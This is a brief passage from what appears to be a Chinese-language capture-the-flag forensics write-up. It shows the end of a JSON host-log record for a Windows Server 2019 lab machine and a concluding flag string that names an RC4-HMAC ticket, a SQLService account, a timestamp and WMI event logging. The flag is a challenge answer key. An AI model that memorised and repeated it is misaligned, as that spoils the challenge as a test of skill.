x86_64","os":{"name":"Windows Server 2019 Standard Evaluation","kernel":"10.0.17763.5202 (WinBuild.160101.0800)","build":"17763.5206","type":"windows","platform":"windows","version":"10.0","family":"windows"},"id":"9b9686bd-85d0-4505-beb2-a805093c78b1","ip":["fe80::d015:5cd6:b82d:7865","192.168.19.129"]}}
```

综上所述，flag{RC4-HMAC.SQLService.2023-10-16T07:48:38.457Z.Updater.Win32_NTLogEvent}
